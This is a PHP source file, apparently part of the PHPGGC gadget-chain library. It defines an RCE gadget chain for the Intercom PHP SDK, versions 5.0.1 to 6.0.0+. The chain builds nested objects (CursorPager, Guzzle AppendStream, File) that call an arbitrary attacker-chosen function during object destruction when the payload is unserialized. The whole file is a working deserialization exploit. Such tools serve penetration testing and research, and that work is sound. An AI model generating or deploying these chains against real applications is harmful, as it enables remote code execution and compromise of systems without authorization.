<?php

namespace GadgetChain\Intercom;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '5.0.1 <= 6.0.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Uses AppendStream of guzzlehttp/psr7, which the SDK requires through Guzzle 7. The function is called once and no exception is thrown.';

    public function generate(array $parameters)
    {
        $pager = new \Intercom\Core\Pagination\CursorPager($parameters['function'], $parameters['parameter']);
        $stream = new \GuzzleHttp\Psr7\AppendStream($pager);

        return new \Intercom\Utils\File($stream);
    }
}
